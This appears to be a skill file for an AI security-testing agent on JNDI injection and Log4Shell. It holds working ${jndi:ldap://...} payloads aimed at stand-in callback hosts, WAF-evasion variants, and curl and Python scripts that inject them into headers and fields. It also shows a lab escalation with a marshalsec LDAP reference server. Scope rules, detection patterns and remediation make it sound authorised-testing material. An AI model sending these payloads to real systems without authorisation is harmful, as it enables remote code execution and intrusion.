---
name: jndi-injection
category: vulnerabilities
aliases: ["jndi", "log4shell", "log4j", "cwe-917"]
description: "JNDI lookup injection: reach InitialContext.lookup through headers, parameters, log lines and error paths, prove the sink with a DNS or LDAP callback, fingerprint the logger and the JDK trust settings, then escalate to remote class loading or deserialization only where the trust policy allows it."
depends_on: [log-injection, ssrf]
---

# JNDI Injection

JNDI is Java's naming and directory lookup API. When attacker input reaches
`InitialContext.lookup()`, the server may make an outbound connection to an
attacker-controlled LDAP, RMI, DNS, or IIOP endpoint. Log4Shell made this
class famous; the underlying sink exists in far more places than Log4j.

The lookup is a parser call: the name is split into a scheme and a remainder,
the provider for that scheme is resolved, and it performs network or local work
before the caller sees an object. A sink is any path that builds a JNDI name
from input: a logged header, a parameter passed to `lookup`, a config value
resolved at refresh, an exception message formatted by a lookup logger.

This file owns the lookup evaluation and the callback that proves it. The log
encoder, the parser and the log reader belong to `log-injection`; the fetch
primitive, address encoding and port map belong to `ssrf`. Cite them and bring
back the artifact this class owns: a response from the target that names your
token.

## Ownership and boundary

The class overlaps with several neighbours, and each overlap has one owner. Pick
the owner by the artifact you can show, not by the payload syntax.

| Question | Owner |
| --- | --- |
| Did a crafted log line forge, split or spoof an event? | `log-injection` (its T10 is the lookup test, the lookup itself is here) |
| Which internal host and port answered, how were addresses encoded, how did the redirect behave? | `ssrf` |
| Is the serialized object and classpath gadget the story? | `insecure-deserialization` |
| Is the evaluated string an expression (`7*7`, `T()`, OGNL) rather than a lookup name? | `expression-language-injection` |
| Did a stored value fire later in a different consumer? | `second-order` |
| Is the callback mechanism itself (collaborator, DNS, exfil channel) the question? | `oast-out-of-band`, `blind-evidence-and-exfil` |

If the payload evaluates arithmetic or calls a method, it is
`expression-language-injection` whatever the delimiters look like. The callback
is proof of evaluation, not execution: hand the object chain to
`insecure-deserialization`.

## When this applies

Use this file when any of these are true:

- The target is a Java service and an input appears in a log line, header, or
  error.
- The application uses Log4j 2, Logback with JNDI lookups, or a custom lookup.
- A parameter is passed to `InitialContext.lookup`, `DirContext.search`, or a
  JNDI template.
- A Java deserialization endpoint accepts a serialized object.
- The stack includes Spring, Tomcat, WebLogic, JBoss, or Jenkins.
- A callback service receives a DNS or LDAP request from the target.

## When not to use

- The target is not Java and has no JNDI sink.
- The input never reaches a lookup or a log formatter.
- The application runs a patched version with lookups disabled and no custom
  sink.
- The program excludes out-of-band or exploit testing.
- The only reachable environment is a sandbox with no egress.

## Mechanism table

Each row is a way for attacker text to reach a lookup. The first test that
confirms the row is named in the last column.

| # | Mechanism | Concrete surface | What makes it injectable | First test |
| --- | --- | --- | --- | --- |
| M1 | Log-message lookup | a logger that formats messages with lookups enabled (Log4j 2 message lookups, a custom converter) | the logged field is interpolated, not just written | J2, J8 |
| M2 | Parameter-to-lookup | endpoints that hand a value to `InitialContext.lookup` or `DirContext.lookup` | the value is used as a JNDI name, so no `${}` wrapper is needed | J4 |
| M3 | Template or helper lookup | Spring `JndiTemplate`, `JndiObjectFactoryBean`, custom helpers | the helper resolves the string as a name and fetches it | J4, J10 |
| M4 | Directory search from input | `DirContext.search(base, filter, ...)` where the filter or base is built from input | the provider issues a query with attacker-chosen name attributes | J4 |
| M5 | Error and exception message | an exception message logged by a lookup-capable logger, or an error page that formats the trace | the formatter evaluates the message, not the API call | J8 |
| M6 | Deserialization endpoint | an endpoint that deserializes a serialized object, or a lookup that returns a serialized object | the object can carry a class factory or a reference the provider fetches | J10 |
| M7 | Local namespace | `java:comp/env/jdbc/...`, environment entries, a custom object factory bound in the local context | a local name can return a data source, a secret, or run a factory constructor | J10 |
| M8 | Naming or directory referral | LDAP provider following a referral or an attribute such as `javaFactory`, `javaCodeBase`, `javaClassName` | the answering server decides where the client goes next | J5, J10 |
| M9 | Config refresh | a property or connection name resolved as a JNDI name on startup or on a refresh endpoint | the value is resolved late, after any input validation on the write path | J4 |
| M10 | Second-order log sink | a stored profile field, username or filename logged later by a lookup logger | the write and the format happen in different requests | J9 |
| M11 | Management surface | an admin or health surface that resolves a submitted JNDI name | the feature exists to look things up, which is the sink | J4 |

The lookup has two halves: the name and the provider. The name is the URL; the
provider is the JNDI `InitialContext` environment or the default provider for the
scheme. A lookup can be local (`java:comp/env/...`) or remote (`ldap://`,
`rmi://`, `dns://`). A filter that blocks `ldap://` may still allow `dns://`;
test each scheme the runtime supports.

Local lookups are not harmless. `java:comp/env/jdbc/...` can return a data source
with credentials, and a custom object factory can run code on lookup. That is why
the sink matters more than the scheme.

## Lookup grammar and provider model

| Scheme | Provider behaviour | What a hit proves | Trust gate |
| --- | --- | --- | --- |
| `ldap://` | resolves the host, connects to 389, reads attributes and referrals | the lookup ran and the host was resolved | `trustURLCodebase=false` blocks `javaCodeBase` loading (8u191+) |
| `ldaps://` | LDAP over TLS, port 636 | the lookup ran where plain LDAP is filtered | same flag |
| `rmi://` | resolves the host, contacts the registry on 1099, returns a reference | the lookup ran and RMI egress is allowed | `trustURLCodebase=false` blocks the fetch (8u121+) |
| `dns://` | the DNS provider builds a query, no TCP listener is needed | the lookup ran; strongest test when TCP egress is filtered | none, it is a resolver call |
| `iiop://`, `corbaname://` | CORBA naming service, usual ports 1050, 2809, 3528 | the lookup ran against a CORBA naming service | same flag for CORBA (8u191+) |
| `java:comp/env/...` | local namespace only | a local object was returned | none; custom factories still run |

The callback is independent of the JDK trust settings. The RCE is not. Remote
class loading is gated by the trust flags above; a lookup that returns a
serialized object is gated separately, and newer JDKs add
`com.sun.jndi.ldap.object.trustSerialData=false` (the 8u351, 11.0.17, 17.0.5 line)
to block LDAP attributes that carry serialized content. A server that made a
callback may still be unable to load a class, and that is a proof ceiling, not a
failed test.

## Log4j message syntax and reachable fields

Log4j 2 lookups add a message-level syntax:

```text
${jndi:ldap://attacker.example:1389/a}
${${lower:j}ndi:ldap://attacker.example:1389/a}
${${::-j}${::-n}${::-d}${::-i}:ldap://attacker.example:1389/a}
```

The lookup is evaluated when the message is formatted, so any logged field is a
candidate: User-Agent, `X-Forwarded-For`, username, search term, error message,
or a value from a header the app echoes.

The vulnerable versions are Log4j 2.0-beta9 through 2.14.1 for CVE-2021-44228;
2.15.0 for CVE-2021-45046; 2.16.0 for CVE-2021-45105; 2.17.0 for CVE-2021-44832.
A version string is a lead, not applicability: confirm the message path, the
lookup setting and the trust flags before you claim a specific CVE. CWE-917 is
the expression weakness anchor and CWE-502 the deserialization anchor.

Three evaluation sites exist in a logging stack and they must be told apart:

1. Message lookups, which format the logged text (the Log4Shell path).
2. Layout and configuration lookups, which resolve placeholders in the logger
   configuration at startup or refresh (M9).
3. Application lookups, where app code calls a lookup helper on a request value
   (M2, M3). A patched message formatter says nothing about this path.

## Target signals

- A Java stack trace with `javax.naming`, `InitialContext`, `JndiTemplate`, or
  `org.apache.logging.log4j`.
- The application reflects `${...}` literally or evaluates it.
- A DNS or LDAP callback from the target after a crafted header.
- Error text: `Lookup failed`, `NameNotFoundException`, `LDAP response`.
- A response that includes the payload with the lookup expanded, or outbound
  egress from the application server to arbitrary hosts.
- A `javax.naming.CommunicationException` or `NamingException` on a malformed
  lookup: the parser rejected your syntax, which still shows a lookup ran.
- A header, cookie or field value echoed in a log viewer with `${...}` visible.

## Setup

Every test below uses these variables. Replace them with an in-scope host and the
field you actually found, and mint the collaborator first.

```bash
export TARGET='https://app.example.com'
export HOST='app.example.com'
export CTRL='jndi-ctl-7f3a'
export TOKEN='<bearer token>'
export OOBURL='<url from oob_create>'
export OOBHOST='<token.host_hint>'
```

## Tests

Run in order and keep the control for every positive: a request with a payload
and a request with the same field set to ordinary text. The control is what
separates a lookup from a reflection.

### J1 - Is the field reflected, and does the literal survive

```bash
curl -sS "$TARGET/" -H "User-Agent: $CTRL" -o /tmp/j1a.body -w 'status=%{http_code} bytes=%{size_download}\n'
curl -sS -G "$TARGET/search" --data-urlencode "q=$CTRL" -o /tmp/j1b.body -w 'status=%{http_code} bytes=%{size_download}\n'
python3 - <<'PY'
import os
mark = os.environ['CTRL'].encode()
for p in ('/tmp/j1a.body', '/tmp/j1b.body'):
    body = open(p, 'rb').read()
    print(p, 'marker_count', body.count(mark), 'bytes', len(body))
PY
```

Zero occurrences is not a negative yet: the value may be formatted only in a log
you cannot see (M1, M10). Continue to J3 and J8 before calling the field inert.

### J2 - Are lookups enabled at all

Local lookups cost no outbound connection. Send a harmless one first: if the
value is evaluated, `${env:NOT_SET}` renders empty and `${sys:user.dir}` renders
a path, while a literal control keeps its braces.

```bash
python3 - <<'PY'
import os, urllib.parse, urllib.request, urllib.error
payloads = {
    'sys':     '${sys:user.dir}',
    'env':     '${env:PATH}',
    'envmiss': '${env:NOT_SET}',
    'ctrl':    'jndi-ctl-7f3a',
}
for name, p in payloads.items():
    url = os.environ['TARGET'] + '/search?' + urllib.parse.urlencode({'q': p})
    try:
        r = urllib.request.urlopen(url, timeout=20)
        body, st = r.read().decode('utf-8', 'replace'), r.status
    except urllib.error.HTTPError as e:
        body, st = e.read().decode('utf-8', 'replace'), e.code
    literal = p in body
    print(f"{name:8} status={st:<4} literal={literal} body_len={len(body)}")
PY
```

Reading: the control must keep its braces. For the payloads, a literal hit means
the formatter did not run; no literal with a changed body means evaluation. If
all three lookups render literally, message lookups are off and you are looking
for M2 or M5 rather than M1.

### J3 - DNS callback from the field that is logged

Mint the token with `oob_create` (`purpose` names the field, `ttl_minutes` stays
short). Put the token in the LDAP host so the provider has to resolve the name,
and keep the control request.

```bash
export OOB='<token>.<host_hint>'
curl -sS "$TARGET/api/login" \
  -H "User-Agent: \${jndi:ldap://$OOB/a}" \
  -H 'Content-Type: application/json' \
  -d '{"username":"probe","password":"probe"}' \
  -o /tmp/j3.body -w 'status=%{http_code} bytes=%{size_download}\n'
curl -sS "$TARGET/api/login" \
  -H "User-Agent: $CTRL" \
  -H 'Content-Type: application/json' \
  -d '{"username":"probe","password":"probe"}' \
  -o /tmp/j3.ctl -w 'status=%{http_code} bytes=%{size_download}\n'
python3 - <<'PY'
import os
for p in ('/tmp/j3.body', '/tmp/j3.ctl'):
    b = open(p, 'rb').read()
    print(p, len(b), 'token' if os.environ['OOB'].encode() in b else 'no-token')
PY
```

Then call `oob_hits` with the `token` from `oob_create`, `after_id` set to the
highest id you have seen and `wait_seconds` 30 to 60. A hit with `proto="dns"`
and the token as a label is the proof. The LDAP TCP connection may never happen:
name resolution comes first, and a DNS hit is still the lookup running.

### J4 - Raw lookup parameter, no `${}` wrapper

A custom sink takes the URL itself, so the payload has no `${}` wrapper. Send the
name, a second name shape and a plain control, then read error text and status.

```bash
curl -sS -G "$TARGET/api/connector/test" --data-urlencode "url=ldap://$OOB/a" -o /tmp/j5a.body -w 'url=%{http_code} bytes=%{size_download}\n'
curl -sS -G "$TARGET/api/connector/test" --data-urlencode "url=$CTRL" -o /tmp/j5b.body -w 'ctrl=%{http_code} bytes=%{size_download}\n'
curl -sS -X POST "$TARGET/api/connector/test" -H 'Content-Type: application/json' -d "{\"jndiName\":\"ldap://$OOB/a\"}" -o /tmp/j5c.body -w 'json=%{http_code} bytes=%{size_download}\n'
python3 - <<'PY'
for p in ('/tmp/j5a.body', '/tmp/j5b.body', '/tmp/j5c.body'):
    t = open(p, 'rb').read().decode('utf-8', 'replace')
    flags = [w for w in ('Lookup', 'NamingException', 'NameNotFound',
                         'Connection refused', 'LDAP', 'invalid')
             if w.lower() in t.lower()]
    print(p, len(t), flags, t[:120].replace('\n', ' '))
PY
```

A status or error-text delta between the name and the plain control is the sink
responding to the name. It is not a callback yet: pair it with J3 or J5.

### J5 - Scheme ladder

Test every scheme the runtime may support, one token per scheme. The response
also tells you which provider is registered: some stacks ship LDAP and DNS but
not RMI or IIOP.

```bash
python3 - <<'PY'
import os, urllib.parse, urllib.request, urllib.error
oob = os.environ.get('OOB', 'token.host_hint')
schemes = {
    'ldap':  '${jndi:ldap://%s/a}' % oob,
    'ldaps': '${jndi:ldaps://%s/a}' % oob,
    'rmi':   '${jndi:rmi://%s/a}' % oob,
    'dns':   '${jndi:dns://%s}' % oob,
    'iiop':  '${jndi:iiop://%s/a}' % oob,
}
for name, p in schemes.items():
    url = os.environ['TARGET'] + '/search?' + urllib.parse.urlencode({'q': p})
    try:
        r = urllib.request.urlopen(url, timeout=20)
        st, text = r.status, r.read().decode('utf-8', 'replace')
    except urllib.error.HTTPError as e:
        st, text = e.code, e.read().decode('utf-8', 'replace')
    err = [w for w in ('Lookup', 'Naming', 'provider', 'scheme', 'unsupported')
           if w.lower() in text.lower()]
    print(f"{name:6} status={st:<4} literal={p in text} errors={err}")
PY
```

Read the callbacks per scheme. Keep the one that produced a hit and record the
ones that produced a provider error; that is a control, not a negative. A DNS
hit with no TCP hit means the resolver path is open and the TCP path is filtered;
that is common and still a valid sink proof. A loopback name
(`ldap://127.0.0.1:1389/a`) answers the reachability question, which belongs to
`ssrf` for the port map; here it only explains why a callback may be missing.

### J6 - Obfuscation ladder when the literal is blocked

Only after the plain form shows evaluation. A WAF that matches a payload string
usually misses the same class written another way, so walk the variants rather
than declaring the target patched.

```bash
curl -sS "$TARGET/api/login" -H 'User-Agent: ${jndi:ldap://'"$OOB"'/a}' \
  -o /tmp/j7a.body -w 'plain=%{http_code}\n'
curl -sS "$TARGET/api/login" -H 'User-Agent: ${${lower:j}ndi:ldap://'"$OOB"'/a}' \
  -o /tmp/j7b.body -w 'lower=%{http_code}\n'
curl -sS "$TARGET/api/login" -H 'User-Agent: ${${upper:j}ndi:ldap://'"$OOB"'/a}' \
  -o /tmp/j7c.body -w 'upper=%{http_code}\n'
curl -sS "$TARGET/api/login" -H 'User-Agent: ${${::-j}${::-n}${::-d}${::-i}:ldap://'"$OOB"'/a}' \
  -o /tmp/j7d.body -w 'empty-default=%{http_code}\n'
```

The requests differ only in how the letters of `jndi` are produced; the payload
library carries the rest. A 200
or a 403 on one shape and a callback from another is the filter differential:
the blocklist matched a string, not the lookup. Never claim the target is safe
because one obfuscated form rendered literally; attribution belongs to J8 and
the callback belongs to `oob_hits`.

### J7 - Logger and version fingerprint

Force a syntax error or a stack trace, and read what the error path names. A
trace names the library and often the parser class without any exploit payload.

```bash
curl -sS "$TARGET/api/login" -H 'User-Agent: ${jndi:}' -o /tmp/j8a.body -w 'jndi-empty=%{http_code}\n'
curl -sS "$TARGET/api/login" -H 'User-Agent: ${jndi:ldap:}' -o /tmp/j8b.body -w 'jndi-bad=%{http_code}\n'
curl -sS -D /tmp/j8.headers "$TARGET/" -o /dev/null
python3 - <<'PY'
import re
names = ['log4j', 'logback', 'log4j2', 'spring', 'tomcat', 'weblogic', 'jboss',
         'jenkins', 'slf4j', 'InitialContext', 'JndiTemplate']
for p in ('/tmp/j8a.body', '/tmp/j8b.body'):
    t = open(p, 'rb').read().decode('utf-8', 'replace')
    print(p, [n for n in names if n.lower() in t.lower()], t[:200].replace('\n', ' '))
h = open('/tmp/j8.headers', 'rb').read().decode('utf-8', 'replace')
print([l for l in h.splitlines() if re.search(r'(?i)(server|x-powered|set-cookie|version)', l)])
PY
```

A served manifest also bounds the CVE without touching the sink:

```bash
curl -sS "$TARGET/META-INF/MANIFEST.MF" -o /tmp/j8.manifest -w 'manifest=%{http_code}\n'
grep -iE 'log4j|Implementation-Version|Bundle-Version' /tmp/j8.manifest | head
```

Record the version and the string that produced it. A version is not a verdict;
J2, J3 and J8 decide whether the sink is live.

### J8 - Logged-field matrix

The same payload in several places, each with its own token so the callback is
attributable. This is the test that finds a field the app logs but never echoes.

```bash
python3 - <<'PY'
import os, json, urllib.parse, urllib.request, urllib.error
base = os.environ['TARGET']
token = '${jndi:ldap://%s.oob.example/a}' % os.environ.get('TOKENLABEL', 'token')
for name, path, headers, body in [
    ('ua', '/', {'User-Agent': token}, None),
    ('referer', '/', {'Referer': token}, None),
    ('query', '/search?q=' + urllib.parse.quote(token), {}, None),
    ('login', '/api/login', {'Content-Type': 'application/json'},
     json.dumps({'username': token, 'password': 'x'})),
    ('invalid', '/api/login', {'Content-Type': 'application/json'},
     json.dumps({'username': {token: 1}, 'password': 'x'})),
]:
    req = urllib.request.Request(base + path,
                                 data=body.encode() if body else None,
                                 headers=headers)
    try:
        r = urllib.request.urlopen(req, timeout=20)
        st, out = r.status, r.read().decode('utf-8', 'replace')
    except urllib.error.HTTPError as e:
        st, out = e.code, e.read().decode('utf-8', 'replace')
    print(f"{name:8} status={st:<4} literal={token in out}")
PY
```

Send each placement with a fresh token label and read `oob_hits` after each one.
A hit whose request-line or user-agent matches that placement is the attribution;
without it, a callback is an anonymous hit and not evidence for that field.

### J9 - Second-order: stored value, later lookup

The write path and the format path differ, so a payload inert on write can fire
on a later action. Store a unique token, trigger the action that logs it, then
check the collaborator inside a bounded window.

```bash
curl -sS -X POST "$TARGET/api/profile" -H 'Content-Type: application/json' \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"displayName":"${jndi:ldap://token.host_hint/a}","bio":"jndi-ctl"}' \
  -o /tmp/j11.set -w 'set=%{http_code}\n'
sleep 2
curl -sS -X POST "$TARGET/api/profile/export" -H "Authorization: Bearer $TOKEN" \
  -o /tmp/j11.trigger -w 'trigger=%{http_code}\n'
python3 - <<'PY'
import time
print('sizes', [len(open(p, 'rb').read()) for p in ('/tmp/j11.set', '/tmp/j11.trigger')])
print('now_utc', time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime()))
PY
```

Read `oob_hits` with `after_id` set to the id you saw before the write, and
correlate the hit time with the trigger time. A hit that arrives hours after the
write is the export or report job formatting the stored value: that is the sink,
and it is also the reason the display name looked inert in J1.

### J10 - Lab-only escalation: object loading and deserialization

This is the ceiling test and it never runs against production. The point is to
learn what your trust-flag observation means, so the report states the ceiling
correctly.

```bash
# Lab container with a known-vulnerable logger (operator lab only)
docker run --rm -p 8080:8080 vulhub/log4j
# Listener on the operator host: answers LDAP with a reference object.
# marshalsec and a gadget generator such as ysoserial run on the operator host,
# never inside the image; the lab is disposable and unnetworked.
java -cp marshalsec.jar marshalsec.jndi.LDAPRefServer "http://127.0.0.1:8000/#Exploit" 1389
python3 -m http.server 8000
```

Then follow the same J3 request at the container, and read the listener output.
The sequence in the answer is: the lookup resolved the name, the LDAP response
carried a reference, the client tried to load the class, and the trust flag on
that JDK allowed or blocked it.

| Lab observation | Claim it supports |
| --- | --- |
| DNS hit only | the lookup ran; the sink is proven; RCE is not |
| connection to 1389, no class fetch | LDAP egress is open; trust flag blocked loading |
| class fetch from the collector | remote class loading is enabled on this JDK |
| serialized attribute accepted, gadget ran | a deserialization chain is live; route it through `insecure-deserialization` |

Do not send a full RMI or LDAP exploit chain to a production target. A DNS
callback with a unique token proves the sink; the version and the trust settings
decide the ceiling, and the report says which ceiling you reached.

## Payload library

Message lookup:

```text
${jndi:ldap://<token>.oob.example/a}
${jndi:ldaps://<token>.oob.example/a}
${jndi:rmi://<token>.oob.example/a}
${jndi:dns://<token>.oob.example}
${jndi:iiop://<token>.oob.example/a}
${${lower:j}ndi:ldap://<token>.oob.example/a}
${${upper:j}ndi:ldap://<token>.oob.example/a}
${${::-j}${::-n}${::-d}${::-i}:ldap://<token>.oob.example/a}
${${env:BARFOO:-j}ndi:ldap://<token>.oob.example/a}
${jndi:${lower:l}${lower:d}a${lower:p}://<token>.oob.example/a}
```

Raw lookup name for a custom sink, one per scheme from the provider table:

```text
ldap://<token>.oob.example/a
rmi://<token>.oob.example/a
```

Header and field placement:

```http
User-Agent: ${jndi:ldap://<token>.oob.example/a}
X-Forwarded-For: ${jndi:dns://<token>.oob.example}
Referer: ${jndi:ldap://<token>.oob.example/a}
```

```json
{"username":"${jndi:ldap://<token>.oob.example/a}"}
```

```text
/search?q=${jndi:ldap://<token>.oob.example/a}
```

## Deployment matrix

| Stack | Behaviour | Practical difference |
| --- | --- | --- |
| Log4j 2.0-beta9 to 2.14.1 | JNDI lookup enabled in message lookups | Log4Shell; any logged input |
| Log4j 2.15.0 | Partial fix: JNDI restricted and configurable | Some protocols and local names still reachable depending on settings |
| Log4j 2.16.0 | Message lookups disabled by default | Message lookups off, app-level lookups remain |
| Log4j 2.17.x | DoS fixes, JNDI still off by default | Version alone does not clear a custom sink |
| Spring / Tomcat | JNDI via `InitialContext` | Sink depends on app code, not framework |
| JDK 8u191+ | `trustURLCodebase=false` for LDAP and CORBA | Remote class loading blocked; callback remains |
| JDK 11+ | Trust defaults changed | Deserialization gadgets still possible |
| JDK 8u351 / 11.0.17 / 17.0.5+ | `trustSerialData` added | LDAP serialized attributes can be blocked separately |
| WebLogic / JBoss | JNDI exposed | IIOP and RMI may be reachable internally |

## Decision tree

```text
field or parameter that may reach a lookup
+- J1 marker echoed
|  +- J2 local lookup evaluated (value changed, braces gone)
|  |  +- J3 DNS hit -> sink proven -> J7 version, then stop
|  |  `- no hit -> J5 scheme ladder -> record negative with the control and reopen rule
|  `- J2 all literal
|     +- J4 error/status delta on a raw name -> custom sink -> J3 against it
|     `- J8 no hit in any logged field -> J9 second-order, then record negative
+- J6 plain payload blocked, obfuscated form hit
|  `- filter matched a string, not the lookup -> report J6 pair + J3 proof
+- J3 hit, J7 says 2.14.x and the host is internet-facing
|  `- callback-only finding, high if unauthenticated; RCE only with J10 lab proof
+- J3 hit, J7 shows 2.16+ or a patched lookup
|  `- still a lookup sink; severity follows the sink and the data, not the CVE
+- J3 hit and J4 shows a local java: name reachable
|  `- object may be a datasource or secret; read type only, then stop
`- no callback anywhere and J5 shows egress blocked
   `- sink may still be live; record the control and the reopen condition, do not call it safe
```

## Validation

A JNDI finding is proved by a callback tied to a request, not by a payload
string in a response. In order:

1. Pair: the same request with the payload and with a plain control, sent inside
   the same window. The payload produces a callback, the control produces none.
2. Token uniqueness: the callback names a token minted for that one request, and
   the hit source address matches the target's egress, not a scanner or your own
   host.
3. Protocol: the hit records the expected protocol (usually `dns` from the host
   resolution, or HTTP if the provider followed a URL).
4. Slot: the field, header or parameter that fired is named, and the J8 or J9
   placement matrix attributes the hit to that slot.
5. Context: the logger and the version, or the custom sink, is identified from
   J7, and whether message lookups are on is stated as observed.
6. Ceiling: callback only, provider error, class fetch, or gadget execution.
   Each is a different finding, and the last two need the lab evidence from J10.

Disconfirm before filing: send the control from a different client and confirm
the hit still corresponds to the target request. Re-run once after a clean
restart of the collector. If no hit appears, use J4 error text and J5 egress to
record a negative with its reopen condition rather than an unproven positive.

## False positives

| What it looks like | Why it mimics JNDI | Discriminator |
| --- | --- | --- |
| The literal is reflected | the page echoes `${jndi:...}` without a callback | no callback and no changed value in J2; a reflection is not evaluation |
| A WAF or scanner callback | the request may come from a scanner, a WAF or a security product, not the target | correlate source address, user-agent and timing with the J3 request |
| The lookup is disabled | 2.16+ or `formatMsgNoLookups=true` blocks it | no callback, J2 renders literally |
| Egress blocked | the network drops the callback though the sink is live | J5 shows a filtered protocol; record the ceiling, not a negative |
| A patched CVE | a version string is not applicability | test the sink; a patched logger may still have a custom lookup |
| A local test harness | a callback from your own machine is not the target | source address and collector logs must show the target host |
| A cached page or CDN | another researcher's token appears | unique token and a cache-busting query |
| A resolver or link prefetch | mail gateways and scanners fetch domains found in content | the hit must follow the request carrying the token, not a content read |
| A database or index echo | the payload is stored and later listed elsewhere | attribute the hit with the J8 slot and J9 time |

Two further rules:

- A blocked payload proves a filter exists, never that the sink is absent. The
  J6 differential is the finding; the 403 is only its control.
- A version match narrows the CVE family; it never proves the vulnerable path
  exists on this host, and the deployment matrix says why.

## Chain to impact

| Chain | Steps | Owner or basis |
| --- | --- | --- |
| JNDI callback to internal discovery | the callback metadata names the egress address; map the network from there | `ssrf` owns the port map; this file supplies the sink |
| JNDI to deserialization RCE | the lookup returns a serialized object; a gadget runs | `insecure-deserialization` owns the gadget |
| JNDI to remote class loading | the LDAP response carries a reference, the JDK trust flag allows the fetch | J10 lab sequence; production claims need the flag evidence |
| Log4Shell to lateral movement | the callback address identifies egress; the next hop needs its own scope | `chain-building` |
| Local lookup to credential exposure | a local name returns a data source or a config object holding secrets | read the type, do not dump; validate with `validating-credentials` |
| Log line to lookup to forged event | a crafted field both forges a log record and fires the lookup | `log-injection` keeps the forged event and the parsers |

Impact ladder, cheapest to most expensive to prove:

1. Lookup evaluation with a control: the sink exists; medium when authenticated,
   high when unauthenticated on an internet-facing host.
2. Egress map: the target can reach an address and protocol it should not.
3. Object return: a local object or remote serialized value; the data
   classification decides the severity.
4. Execution: the lab gadget runs a benign marker; production claims need the
   same chain observed against the real target and authorized scope.

State the ceiling you reached. A callback alone is not RCE, and a refused class
load is a statement about the trust flag, not a failed finding.

## Evidence bar

| Grade | What you hold | What it supports | What it does not |
| --- | --- | --- | --- |
| E1 | payload sent, literal reflected | a lead | no evaluation |
| E2 | payload and control pair, one callback with token and source | JNDI lookup evaluation | no object, no execution |
| E3 | E2 plus field attribution, logger and version, slot matrix | a filed sink finding with a bounded CVE range | no code execution claim |
| E4 | E3 plus lab or in-scope class fetch or gadget marker | remote class loading or deserialization impact | sustained access claims |
| E4 blind | callback-only with clean re-run and egress map | blind lookup sink | impact without the object or execution proof |

Before filing: the payload request and the control request are both captured
through the platform so they replay; the `oob_hits` record with `remote_addr`,
user-agent and protocol is quoted; the field and the logger are named; the
version source is a response line, not a guess; the ceiling sentence is written.
Not proof: a rendered page, a reflected payload, a 403 from a WAF, a stack trace
alone, a DNS hit on a domain that a mail gateway prefetched, a canned
`javax.naming` trace from a sample.

## Platform execution path

1. `chain-building` with `vulnclass="jndi-injection"` for the class skeleton
   and proof bar; `text` when the name does not resolve.
2. `program_intel` `action="scope"` with `platform` and `handle` for scope and
   out-of-band rules; `action="detail"` when the policy bounds callbacks.
3. `traffic_search` `host` with `contains` for endpoints reaching the sink
   (`login`, `search`, `connector`, `preview`, `export`) or `body_contains` for
   the field; `traffic_get` `id`; `traffic_blob` `hash` when truncated. Replay
   through the capture proxy so the payload and control pair is stored.
4. `obsidra_test_account` `action="plan"` with `host` or `signup_url`;
   `action="register"` `max_accounts=1` when the sink needs a login;
   `action="email_check"` when registration needs mail; `action="delete"` after.
5. `oob_create` with `purpose` naming the field and a short `ttl_minutes`; check
   `configured` before trusting the URL. Put the `url` in the payload, or
   `<token>.<host_hint>` for DNS payloads. Then `oob_hits` with `token`,
   `after_id` and `wait_seconds` 30 to 60, and quote `remote_addr`, `user_agent`,
   path and protocol in the evidence.
6. `insert_assets` a `service` asset for the Java service and an `endpoint`
   asset for the route carrying the field, with upper-case `method` and `params`.
7. `record_fact` once per verdict: `summary` the classification, `detail`
   the field, logger, version and trust
   flags, `evidence` one line with the hit id, `confidence` `observed` or
   `inferred`; put the clean negative control in `facts[]`.
8. `report_finding` with `vulnclass="jndi-injection"`, a `name` that is a title
   (class plus feature plus field), `severity`, `summary`, `evidence`,
   `description` with the sink and the trust context, `impact` bounded to the
   ceiling reached, `remediation`, `asset_ids`, `intent_id`, and `traffic_refs`
   roles `baseline` and `proof`.
9. `bind_finding_traffic` with `finding_id` and the verified refs, then
   `get_finding_traffic` and `update_finding_report` with the `evidence_version`
   read; `list_findings` first for duplicates.
10. `browser_session` for a UI-only admin feature; `js_pipeline` when the field
    name is only in the admin bundle. `update_finding_escalation` only when the
    object or execution evidence raises the ceiling.

## Safety and stop rules

- One token, one field, one callback at a time; a flood trips rate limits.
- Stop at the callback on production. The lab owns the class-loading and gadget
  sequence; a production RCE attempt without scope is out of bounds.
- Never point a callback at a third party. The collector must be yours and the
  program must allow out-of-band testing.
- Do not dump a local data source or secret to prove the sink; the object type
  and a returned value are enough.
- If the program excludes exploit validation, record callback and version, then stop.
- Keep the token TTL short and record the expiry; a live URL in a report is a
  live endpoint.
- Log retention: the callback is the evidence; the log line that fired it may
  rotate.

## Detection engineering

- A DNS or LDAP callback from a Java host to a new domain.
- A `${jndi:` string in a request or a log line.
- A `Lookup failed` or `NameNotFoundException` in a log.
- An outbound LDAP or RMI connection from a web worker.
- A Log4j version in a manifest or a stack, or a class load from a remote codebase.
- A burst of single-label DNS names under one domain.

```text
request =~ /\$\{.*jndi:/
log.message =~ /Lookup failed|NameNotFoundException|NamingException/
network.dst_port IN (389, 636, 1099, 1389, 1050) FROM web_tier
```

A rule on `Lookup failed` also fires on a misconfigured data source; correlate
with the request before alerting.

## Remediation

- Update Log4j and set `formatMsgNoLookups=true` where the version still reads it.
- Disable JNDI lookups and remote class loading in the application.
- Set `com.sun.jndi.ldap.object.trustURLCodebase=false` and the RMI and CORBA
  equivalents; on current JDKs also consider
  `com.sun.jndi.ldap.object.trustSerialData=false`.
- Block egress from application servers; a lookup that cannot reach out is a
  logged error, not an exploit.
- Do not log raw user input in a lookup-capable logger, and never build a JNDI
  name from a request value.
- Allowlist the JNDI names the application actually uses.
- Add a test with a DNS callback to the release checklist.

```properties
# Log4j 2.15 and later
log4j2.formatMsgNoLookups=true
```

```java
// Disable remote class loading for the naming providers
System.setProperty("com.sun.jndi.ldap.object.trustURLCodebase", "false");
System.setProperty("com.sun.jndi.rmi.object.trustURLCodebase", "false");
System.setProperty("com.sun.jndi.cosnaming.object.trustURLCodebase", "false");
```

## Corpus basis

The corpus has no direct JNDI or Log4Shell record. That is a coverage fact, not a
reason to invent one; each mechanism above is transferred from a record that
establishes the same primitive elsewhere.

| Id | What it establishes here |
| --- | --- |
| `synack-021` | Java-side remote invocation: an exposed naming/registry port is not RCE, the deploy step needs an outbound class-loading URL, and enumeration plus invocation plus execution are separate evidence steps. Basis of M6, J10 and the evidence ladder. |
| `synack-020` | A filter at one parse site does not protect a second, and a blind callback is not the impact. Basis of M1 versus M2 and the callback-versus-object ceiling. |
| `synack-024` | A blocklist matches payload strings, so alternative class members must be enumerated. Basis of the J6 obfuscation and scheme ladders. |
